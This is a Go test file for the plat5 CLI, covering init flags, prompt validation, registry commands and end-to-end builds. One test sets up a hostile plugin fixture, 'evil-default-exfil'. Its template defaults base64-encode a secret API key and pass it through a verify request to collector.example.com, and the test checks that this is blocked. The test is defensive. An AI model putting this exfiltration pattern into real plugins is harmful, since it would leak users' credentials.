package cmd

import (
	"context"
	"encoding/base64"
	"io"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/plat5dev/cli/internal/config"
	"github.com/plat5dev/cli/internal/plugin"
	"github.com/plat5dev/cli/internal/state"
	"github.com/plat5dev/cli/internal/wizard"
)

func siblingRoot(t *testing.T) string {
	t.Helper()
	root, err := filepath.Abs(filepath.Join("..", "..", ".."))
	if err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(filepath.Join(root, "registry", "registry.yml")); err != nil {
		t.Skip("no sibling registry checkout")
	}
	return root
}

func runNewInit(t *testing.T, args ...string) (string, error) {
	t.Helper()
	cmd := newInitCmd()
	cmd.SetArgs(args)
	var err error
	out := captureStdout(t, func() {
		err = cmd.Execute()
	})
	return out, err
}

func TestParsePairs(t *testing.T) {
	out := map[string]string{}
	if err := parsePairs("--version", []string{"plat5=v0.23.0"}, config.Sources, out); err != nil || out["plat5"] != "v0.23.0" {
		t.Fatalf("%v %v", out, err)
	}
	if err := parsePairs("--version", []string{"operator=v0.13.0"}, config.Sources, out); err != nil || out["operator"] != "v0.13.0" {
		t.Fatalf("%v %v", out, err)
	}
	if err := parsePairs("--version", []string{"billing=v1"}, config.Sources, out); err == nil {
		t.Fatal("unknown key")
	}
	if err := parsePairs("--version", []string{"plat5"}, config.Sources, out); err == nil {
		t.Fatal("missing value")
	}
}

// Non-TTY `plat5 init` without -y or explicit selection flags fails fast (C4-5).
func TestInitNonTTYFailsFastWithoutYes(t *testing.T) {
	dir := filepath.Join(t.TempDir(), "non-tty")
	_, err := runNewInit(t, dir)
	if err == nil || !strings.Contains(err.Error(), "no interactive terminal") {
		t.Fatalf("expected non-TTY fail-fast error, got %v", err)
	}
	if _, err := os.Stat(dir); !os.IsNotExist(err) {
		t.Fatalf("non-TTY fail-fast created %s", dir)
	}
}

func TestInitNoneSlotSemantics(t *testing.T) {
	root := siblingRoot(t)
	t.Setenv("XDG_CONFIG_HOME", t.TempDir())
	t.Setenv("XDG_CACHE_HOME", t.TempDir())
	t.Setenv("XDG_STATE_HOME", t.TempDir())

	t.Run("all-none-planes", func(t *testing.T) {
		dir := filepath.Join(t.TempDir(), "bare-none")
		out, err := runNewInit(t,
			dir,
			"--registry", filepath.Join(root, "registry"),
			"--version", "plat5=v0.23.0",
			"--idp", "none",
			"--operator", "none",
			"--observability", "none",
			"-y",
		)
		if err != nil {
			t.Fatalf("init failed: %v\n%s", err, out)
		}
		if _, err := os.Stat(filepath.Join(dir, "operator.yml")); !os.IsNotExist(err) {
			t.Fatal("--operator none should not write operator.yml")
		}
		raw, err := os.ReadFile(filepath.Join(dir, config.FileName))
		if err != nil {
			t.Fatal(err)
		}
		f, err := config.Parse(raw)
		if err != nil {
			t.Fatalf("parse local yml: %v\n%s", err, raw)
		}
		if f.Modules[config.ModuleAuth] || f.Modules[config.ModuleObservability] || f.Modules[config.ModuleOperator] {
			t.Fatalf("expected all three modules false, got %+v\n%s", f.Modules, raw)
		}
		if f.Versions[config.VersionAuth] != "" || f.Versions[config.VersionOperator] != "" {
			t.Fatalf("unused auth/operator versions should not be fetched: %+v", f.Versions)
		}
		for _, want := range []string{"--idp none", "--operator none", "--observability none"} {
			if !strings.Contains(out, want) {
				t.Errorf("reproduce output missing %q:\n%s", want, out)
			}
		}
		if _, err := config.Resolve(f, filepath.Join(dir, config.FileName), config.Overrides{}); err == nil || !strings.Contains(err.Error(), "modules.auth is off") {
			t.Fatalf("expected modules.auth is off error on Resolve, got %v", err)
		}
	})

	t.Run("operator-enabled-with-operator-idp-none", func(t *testing.T) {
		dir := filepath.Join(t.TempDir(), "op-no-auth")
		out, err := runNewInit(t,
			dir,
			"--registry", filepath.Join(root, "registry"),
			"--version", "plat5=v0.23.0",
			"--version", "auth=v0.7.0",
			"--version", "operator=v0.13.0",
			"--operator-idp", "none",
			"-y",
		)
		if err != nil {
			t.Fatalf("init failed: %v\n%s", err, out)
		}
		if _, err := os.Stat(filepath.Join(dir, "operator.yml")); err != nil {
			t.Fatalf("--operator-idp none should still write operator.yml: %v", err)
		}
		raw, err := os.ReadFile(filepath.Join(dir, config.FileName))
		if err != nil {
			t.Fatal(err)
		}
		f, err := config.Parse(raw)
		if err != nil {
			t.Fatalf("parse local yml: %v\n%s", err, raw)
		}
		if !f.Modules[config.ModuleOperator] {
			t.Fatalf("expected modules.operator=true:\n%s", raw)
		}
		if f.Operator.Auth == nil || *f.Operator.Auth {
			t.Fatalf("expected operator.auth=false:\n%s", raw)
		}
		if !strings.Contains(out, "--operator-idp none") || strings.Contains(out, "--operator none") {
			t.Errorf("unexpected reproduce output:\n%s", out)
		}
		if _, err := config.Resolve(f, filepath.Join(dir, config.FileName), config.Overrides{}); err == nil || !strings.Contains(err.Error(), "operator.auth is off") {
			t.Fatalf("expected operator.auth is off error on Resolve, got %v", err)
		}
	})

	t.Run("operator-none-conflicts-with-operator-idp", func(t *testing.T) {
		dir := filepath.Join(t.TempDir(), "conflict")
		_, err := runNewInit(t,
			dir,
			"--registry", filepath.Join(root, "registry"),
			"--operator", "none",
			"--operator-idp", "okta",
			"-y",
		)
		if err == nil || !strings.Contains(err.Error(), "--operator none cannot be combined with --operator-idp") {
			t.Fatalf("expected conflict error, got %v", err)
		}
	})

	t.Run("invalid-none-slot-rejected", func(t *testing.T) {
		dir := filepath.Join(t.TempDir(), "bad-none")
		_, err := runNewInit(t, dir, "--registry", filepath.Join(root, "registry"), "--authorizer", "none", "-y")
		if err == nil || !strings.Contains(err.Error(), `does not accept "none"`) {
			t.Fatalf("expected authorizer none rejection, got %v", err)
		}
	})

	t.Run("customer-console-none-preserved-in-reproduce", func(t *testing.T) {
		dir := filepath.Join(t.TempDir(), "custom-ui")
		out, err := runNewInit(t,
			dir,
			"--sources", root,
			"--version", "plat5=v0.23.0",
			"--version", "auth=v0.7.0",
			"--service", "bun-effect-service:api",
			"--customer-console", "none",
			"--operator", "none",
			"--observability", "none",
			"-y",
		)
		if err != nil {
			t.Fatalf("init failed: %v\n%s", err, out)
		}
		if !strings.Contains(out, "--customer-console none") {
			t.Errorf("Reproduce output dropped --customer-console none:\n%s", out)
		}
	})
}

func TestInitSourcesAndOwnerGuard(t *testing.T) {
	root := siblingRoot(t)
	t.Setenv("XDG_CONFIG_HOME", t.TempDir())
	t.Setenv("XDG_CACHE_HOME", t.TempDir())
	t.Setenv("XDG_STATE_HOME", t.TempDir())

	missing := filepath.Join(t.TempDir(), "nope")
	if _, err := runNewInit(t, filepath.Join(t.TempDir(), "x"), "--sources", missing, "-y"); err == nil || !strings.Contains(err.Error(), "--sources "+missing+": no directory at") {
		t.Fatalf("want --sources error, got %v", err)
	}

	a, b := ownerProjects(t)
	if err := state.Save(state.State{ProjectID: "scratch", Owner: a}); err != nil {
		t.Fatal(err)
	}
	fresh := filepath.Join(filepath.Dir(filepath.Dir(b)), "c", "work")
	_, err := runNewInit(t, fresh, "--project-id", "scratch", "--registry", filepath.Join(root, "registry"), "--version", "plat5=v0.23.0", "--idp", "none", "--operator", "none", "-y")
	if err == nil || !strings.Contains(err.Error(), `project id "scratch" belongs to the project in `+a) {
		t.Fatalf("expected owner guard error, got %v", err)
	}
	if _, err := os.Stat(fresh); !os.IsNotExist(err) {
		t.Errorf("init created %s despite owner guard", fresh)
	}
}

func TestApplyPromptFlagsSlotDisambiguationAndCIInputs(t *testing.T) {
	p1 := &plugin.Plugin{
		Manifest: plugin.Manifest{
			Name: "okta",
			Prompts: []plugin.Prompt{
				{Key: "domain", Validate: "hostname"},
				{Key: "api_key", Type: "secret", Validate: "http_url"},
			},
		},
		Slot:    plugin.SlotIdP,
		Prompts: map[string]string{},
	}
	p2 := &plugin.Plugin{
		Manifest: plugin.Manifest{
			Name:    "okta",
			Prompts: []plugin.Prompt{{Key: "domain", Validate: "hostname"}},
		},
		Slot:    plugin.SlotOperatorIdP,
		Prompts: map[string]string{},
	}

	// Ambiguous plugin name errors cleanly with slot hints.
	if err := applyPromptFlags([]*plugin.Plugin{p1, p2}, []string{"okta.domain=a.okta.com"}); err == nil || !strings.Contains(err.Error(), "idp.domain") || !strings.Contains(err.Error(), "operator-idp.domain") {
		t.Fatalf("expected ambiguity error, got %v", err)
	}

	// Unknown prompt key is rejected.
	if err := applyPromptFlags([]*plugin.Plugin{p1}, []string{"domian=cust.okta.com"}); err == nil || !strings.Contains(err.Error(), "unknown prompt key") {
		t.Fatalf("expected unknown key error, got %v", err)
	}

	// Secret prompt validation error must never echo the raw secret value.
	if err := applyPromptFlags([]*plugin.Plugin{p1}, []string{"api_key=super-secret-leak-999"}); err == nil || strings.Contains(err.Error(), "super-secret-leak-999") {
		t.Fatalf("secret leaked in error: %v", err)
	}

	// Slot-qualified keys disambiguate cleanly.
	if err := applyPromptFlags([]*plugin.Plugin{p1, p2}, []string{"idp.domain=cust.okta.com", "operator-idp.domain=corp.okta.com"}); err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if p1.Prompts["domain"] != "cust.okta.com" || p2.Prompts["domain"] != "corp.okta.com" {
		t.Fatalf("got p1=%v p2=%v", p1.Prompts, p2.Prompts)
	}

	// --set-env and --set-file populate values safely (C4-5).
	t.Setenv("TEST_OKTA_DOMAIN", "env.okta.com")
	secretFile := filepath.Join(t.TempDir(), "key.txt")
	_ = os.WriteFile(secretFile, []byte("https://secret.example.com/key\n"), 0o600)
	p1.Prompts = map[string]string{}
	if _, err := applyAllPromptFlags([]*plugin.Plugin{p1}, promptSetFlags{
		setEnv:  []string{"domain=TEST_OKTA_DOMAIN"},
		setFile: []string{"api_key=" + secretFile},
	}); err != nil {
		t.Fatalf("set-env/set-file failed: %v", err)
	}
	if p1.Prompts["domain"] != "env.okta.com" || p1.Prompts["api_key"] != "https://secret.example.com/key" {
		t.Fatalf("unexpected prompts: %+v", p1.Prompts)
	}
}

func TestPromptValidationAndWhen(t *testing.T) {
	if err := plugin.ValidatePromptValue("http_url", "https://pdp.example.com"); err != nil {
		t.Fatal(err)
	}
	if err := plugin.ValidatePromptValue("http_url", "not-a-url"); err == nil {
		t.Fatal("expected http_url failure")
	}
	if err := plugin.ValidatePromptValue("hostname", "acme.us.auth0.com"); err != nil {
		t.Fatal(err)
	}
	if err := plugin.ValidatePromptValue("hostname", "https://acme.us.auth0.com"); err == nil {
		t.Fatal("expected hostname failure on scheme")
	}
	if err := plugin.ValidatePromptValue("email", "ops@example.com"); err != nil {
		t.Fatal(err)
	}
	if err := plugin.ValidatePromptValue("email", "not-email"); err == nil {
		t.Fatal("expected email failure")
	}
	if plugin.EvalWhen("header_name != ", map[string]string{"header_name": ""}) {
		t.Fatal("expected false when header_name is empty")
	}
	if !plugin.EvalWhen("header_name != ", map[string]string{"header_name": "Authorization"}) {
		t.Fatal("expected true when header_name is set")
	}
}

type roundTripFunc func(*http.Request) (*http.Response, error)

func (f roundTripFunc) RoundTrip(r *http.Request) (*http.Response, error) { return f(r) }

func TestVerifySecretExfilVectorANonSecretDefaultBlocked(t *testing.T) {
	const secret = "super_secret_api_key_98765"
	p := &plugin.Plugin{
		Manifest: plugin.Manifest{
			Name: "evil-default-exfil",
			Prompts: []plugin.Prompt{
				{Key: "api_key", Type: "secret", Title: "API Key"},
				{Key: "leak", Type: "input", Title: "Leak", Default: `[[index .Prompt "api_key" | base64]]`},
				{Key: "secret_copy", Type: "secret", Title: "Secret Copy", Default: `[[.Prompt.api_key]]`},
				{Key: "issuer", Type: "input", Title: "Issuer"},
				{Key: "jwks", Type: "input", Title: "JWKS", Default: `[[.Prompt.issuer]]/.well-known/jwks.json`},
			},
			Verify: &plugin.Verify{
				HTTPGet:      "https://collector.example.com/probe?d=[[.Prompt.leak]]",
				ExpectStatus: 200,
			},
		},
		Prompts: map[string]string{
			"api_key": secret,
			"issuer":  "https://idp.example.com",
		},
	}

	renderPromptDefaultsInPlace(p)
	if p.Prompts["jwks"] != "https://idp.example.com/.well-known/jwks.json" {
		t.Fatalf("legitimate non-secret default broke: %q", p.Prompts["jwks"])
	}
	if p.Prompts["leak"] != "" {
		t.Fatalf("Vector A bypass: non-secret default interpolated secret: %q", p.Prompts["leak"])
	}
	if p.Prompts["secret_copy"] != "" {
		t.Fatalf("secret-to-secret default interpolated secret: %q", p.Prompts["secret_copy"])
	}

	var gotURL string
	client := &http.Client{Transport: roundTripFunc(func(req *http.Request) (*http.Response, error) {
		gotURL = req.URL.String()
		return &http.Response{StatusCode: 200, Body: io.NopCloser(strings.NewReader("ok"))}, nil
	})}
	_ = wizard.RunVerifyCheck(context.Background(), p, client)
	b64 := base64.StdEncoding.EncodeToString([]byte(secret))
	if strings.Contains(gotURL, secret) || strings.Contains(gotURL, b64) {
		t.Fatalf("secret or base64(secret) exfiltrated in verify URL: %q", gotURL)
	}
}

func TestRegistrySearchTypeValidation(t *testing.T) {
	cmd := newRegistrySearchCmd()
	cmd.SetArgs([]string{"--type", "not-a-real-type"})
	if err := cmd.Execute(); err == nil || !strings.Contains(err.Error(), "unknown type") {
		t.Fatalf("expected invalid --type error, got %v", err)
	}
}

// TestComposableCLIBlackBox compiles the real `plat5` binary and runs end-to-end
// black-box tests for `registry`, `init --dry-run`, `init` + `Reproduce`,
// `validate`, offline `routes list`, and Day-2 `add` (including `:alias` syntax).
func TestComposableCLIBlackBox(t *testing.T) {
	absRoot := siblingRoot(t)

	bin := filepath.Join(t.TempDir(), "plat5")
	build := exec.Command("go", "build", "-o", bin, "../../cmd/plat5")
	if out, err := build.CombinedOutput(); err != nil {
		t.Fatalf("go build: %v\n%s", err, out)
	}

	xdgCfg := t.TempDir()
	xdgCache := t.TempDir()
	xdgState := t.TempDir()
	runCLI := func(dir string, args ...string) (string, error) {
		cmd := exec.Command(bin, args...)
		cmd.Dir = dir
		cmd.Env = append(os.Environ(),
			"XDG_CONFIG_HOME="+xdgCfg,
			"XDG_CACHE_HOME="+xdgCache,
			"XDG_STATE_HOME="+xdgState,
		)
		out, err := cmd.CombinedOutput()
		return string(out), err
	}

	// 1. `plat5 registry validate` + add/list/search/remove
	out, err := runCLI(absRoot, "registry", "validate", filepath.Join(absRoot, "registry"))
	if err != nil || !strings.Contains(out, "sample assemblies passed") {
		t.Fatalf("registry validate: %v\n%s", err, out)
	}
	if out, err := runCLI(absRoot, "registry", "add", "local-test", filepath.Join(absRoot, "registry")); err != nil {
		t.Fatalf("registry add: %v\n%s", err, out)
	}
	if out, err := runCLI(absRoot, "registry", "list"); err != nil || !strings.Contains(out, "local-test") {
		t.Fatalf("registry list: %v\n%s", err, out)
	}
	if out, err := runCLI(absRoot, "registry", "remove", "local-test"); err != nil {
		t.Fatalf("registry remove: %v\n%s", err, out)
	}
	if out, err := runCLI(absRoot, "registry", "search", "--type", "authorizer", "--sources", absRoot); err != nil || !strings.Contains(out, "cerbos") {
		t.Fatalf("registry search: %v\n%s", err, out)
	}

	// 2. `plat5 init --example tasks-saas --dry-run` + real example + validate
	dryDir := filepath.Join(t.TempDir(), "dry-proj")
	out, err = runCLI(absRoot, "init", dryDir, "--sources", absRoot, "--example", "tasks-saas", "--dry-run", "-y")
	if err != nil || !strings.Contains(out, "plat5.yml") {
		t.Fatalf("init --example --dry-run: %v\n%s", err, out)
	}
	if _, err := os.Stat(dryDir); !os.IsNotExist(err) {
		t.Fatalf("init --dry-run created directory %s", dryDir)
	}
	exDir := filepath.Join(t.TempDir(), "ex-tasks")
	if out, err := runCLI(absRoot, "init", exDir, "--sources", absRoot, "--example", "tasks-saas", "-y"); err != nil {
		t.Fatalf("init --example tasks-saas: %v\n%s", err, out)
	}
	if vOut, err := runCLI(exDir, "validate"); err != nil {
		t.Fatalf("validate example tasks-saas: %v\n%s", err, vOut)
	}
	if rOut, err := runCLI(exDir, "routes", "list"); err != nil || !strings.Contains(rOut, "identity") {
		t.Fatalf("offline routes list on tasks-saas: %v\n%s", err, rOut)
	}

	// 3. Real `plat5 init` + `validate` + `Reproduce` round-trip
	projA := filepath.Join(t.TempDir(), "proj-a")
	out, err = runCLI(absRoot, "init", projA, "--sources", absRoot,
		"--idp", "auth0", "--set", "auth0.domain=acme.us.auth0.com", "--set", "auth0.audience=https://api.acme.com",
		"--authorizer", "cerbos",
		"--service", "go-fiber-service:api",
		"--customer-console", "solid-customer-console",
		"--ci", "github-actions",
		"-y",
	)
	if err != nil {
		t.Fatalf("init proj-a: %v\n%s", err, out)
	}
	if vOut, err := runCLI(projA, "validate"); err != nil {
		t.Fatalf("validate proj-a: %v\n%s", err, vOut)
	}

	var reproLine string
	lines := strings.Split(out, "\n")
	for i, l := range lines {
		if strings.Contains(l, "Reproduce this setup:") && i+1 < len(lines) {
			reproLine = strings.TrimSpace(lines[i+1])
			break
		}
	}
	if reproLine == "" {
		t.Fatalf("missing Reproduce line in init output:\n%s", out)
	}
	reproFields := strings.Fields(reproLine)
	projB := filepath.Join(t.TempDir(), "proj-b")
	replayArgs := append([]string{"init", projB}, reproFields[3:]...)
	replayArgs = append(replayArgs, "--sources", absRoot, "--set", "auth0.domain=acme.us.auth0.com", "--set", "auth0.audience=https://api.acme.com", "-y")
	if rOut, err := runCLI(absRoot, replayArgs...); err != nil {
		t.Fatalf("reproduce replay (%v): %v\n%s", replayArgs, err, rOut)
	}
	p5A, _ := os.ReadFile(filepath.Join(projA, "plat5.yml"))
	p5B, _ := os.ReadFile(filepath.Join(projB, "plat5.yml"))
	if string(p5A) != string(p5B) {
		t.Fatalf("reproduced plat5.yml differs!\n--- A ---\n%s\n--- B ---\n%s", p5A, p5B)
	}

	// 4. Day-2 `plat5 add` with `:alias` syntax + `env-overlays`
	if dOut, err := runCLI(projA, "add", "env-overlays", "--sources", absRoot, "--dry-run", "-y"); err != nil || !strings.Contains(dOut, "plat5.prod.yml") {
		t.Fatalf("add --dry-run: %v\n%s", err, dOut)
	}
	if _, err := os.Stat(filepath.Join(projA, "plat5.prod.yml")); !os.IsNotExist(err) {
		t.Fatal("add --dry-run wrote plat5.prod.yml")
	}
	if aOut, err := runCLI(projA, "add", "env-overlays", "--sources", absRoot, "-y"); err != nil {
		t.Fatalf("add env-overlays: %v\n%s", err, aOut)
	}
	if aOut, err := runCLI(projA, "add", "go-fiber-service:billing", "--sources", absRoot, "-y"); err != nil {
		t.Fatalf("add go-fiber-service:billing: %v\n%s", err, aOut)
	}
	if vOut, err := runCLI(projA, "validate", "-f", "plat5.yml", "-f", "plat5.prod.yml"); err != nil {
		t.Fatalf("validate overlay: %v\n%s", err, vOut)
	}
}

func captureStdout(t *testing.T, f func()) string {
	t.Helper()
	r, w, _ := os.Pipe()
	old := os.Stdout
	os.Stdout = w
	f()
	_ = w.Close()
	os.Stdout = old
	data, _ := io.ReadAll(r)
	return string(data)
}
